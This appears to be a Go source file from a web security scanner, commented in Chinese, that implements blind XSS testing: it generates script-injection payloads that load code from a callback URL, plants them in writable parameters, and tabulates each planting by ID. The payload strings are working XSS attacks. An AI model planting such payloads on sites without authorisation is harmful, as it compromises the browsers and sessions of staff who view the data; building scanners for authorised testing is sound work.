package scanner

import (
	"context"
	"fmt"
	"strings"
	"sync"

	"github.com/r1s1226/rscan/internal/detect"
	"github.com/r1s1226/rscan/internal/model"
)

// BlindPlant 是一次盲打投放的记录。
type BlindPlant struct {
	ID       string // 唯一标识, 回调到达时用它反查投放位置
	URL      string
	Method   string
	Param    string
	Location model.ParamLocation
	Payload  string
}

// blindPayloads 生成盲打载荷。
//
// 盲打针对的是那些当场看不到结果的位置: 客服工单、后台日志、管理面板、
// 邮件通知。数据在这些地方被渲染时, 触发的是运维或客服的浏览器,
// 扫描器永远看不到响应, 所以只能靠外带回调来确认。
//
// 每条载荷都带一个唯一 ID。回调到达时按 ID 就能反查出是哪个参数打进去的 ——
// 没有这一步, 收到回调也不知道该怎么复现。
func blindPayloads(callback, id string) []string {
	base := strings.TrimSuffix(callback, "/") + "/" + id
	return []string{
		`"><script src=` + base + `></script>`,
		`'"></textarea><script src=` + base + `></script>`,
		`<img src=x onerror=import('` + base + `')>`,
		`javascript:import('` + base + `')`,
	}
}

// ScanBlind 向可写入的注入点投放盲打载荷。
//
// 这一步会真的发送攻击载荷, 所以只在显式给出回调地址时才执行。
// 它不产出漏洞结论 —— 结论要等回调到达, 可能是几分钟, 也可能是几天之后。
// 扫描器能做的是把投放位置记清楚, 让回调到达时有据可查。
func (s *Scanner) ScanBlind(ctx context.Context, points []*model.InjectionPoint, callback string) []BlindPlant {
	if callback == "" || len(points) == 0 {
		return nil
	}

	var (
		mu     sync.Mutex
		plants []BlindPlant
		wg     sync.WaitGroup
		semCh  = make(chan struct{}, s.cfg.Concurrency)
		total  = len(points)
		done   int
	)

	for _, p := range points {
		if ctx.Err() != nil {
			break
		}
		wg.Add(1)
		semCh <- struct{}{}
		go func(p *model.InjectionPoint) {
			defer wg.Done()
			defer func() { <-semCh }()

			id := "b" + detect.RandToken(10)
			var planted []BlindPlant
			limited := false // 登记的那一次投放收到的是限速响应

			for _, pv := range blindPayloads(callback, id) {
				if ctx.Err() != nil {
					return
				}
				req := inject(p, pv)
				s.Stats.PayloadsSent.Add(1)
				resp, err := s.cli.Do(ctx, req)
				if err != nil {
					continue
				}
				if resp.RateLimited {
					// 载荷多半没送达: 投放表照旧登记 (请求序列和表都与以前一致), 只在进度里如实标注。
					s.noteAuxInconclusive(req.URL)
				}
				if resp.Blocked {
					s.noteBlocked(req.URL)
					continue
				}
				limited = resp.RateLimited
				planted = append(planted, BlindPlant{
					ID: id, URL: effectiveURL(req), Method: req.Method,
					Param: p.Name, Location: p.Location, Payload: pv,
				})
				break // 一个注入点投一条即可, 多了只是给对方增加噪声
			}

			mu.Lock()
			plants = append(plants, planted...)
			done++
			n := done
			mu.Unlock()

			if s.Progress != nil {
				result := "planted " + id
				if len(planted) == 0 {
					result = "plant failed"
				} else if limited {
					result += " (target rate limited, may not have arrived)"
				}
				s.Progress(Event{
					Stage: "blind", Done: n, Total: total,
					Method: p.Base.Method, URL: shortURL(p.Base.URL),
					Param: p.Name, Result: result,
				})
			}
		}(p)
	}
	wg.Wait()
	return plants
}

// BlindTable 把投放记录整理成可读的对照表。
func BlindTable(plants []BlindPlant, callback string) string {
	if len(plants) == 0 {
		return ""
	}
	var b strings.Builder
	fmt.Fprintf(&b, "Blind XSS plants (callback URL %s)\n", callback)
	fmt.Fprintf(&b, "When a callback arrives, look up the ID from its path in this table to find the injection point.\n\n")
	for _, p := range plants {
		fmt.Fprintf(&b, "  %s  %s %s  parameter %s (%s)\n",
			p.ID, p.Method, p.URL, p.Param, p.Location)
	}
	return b.String()
}
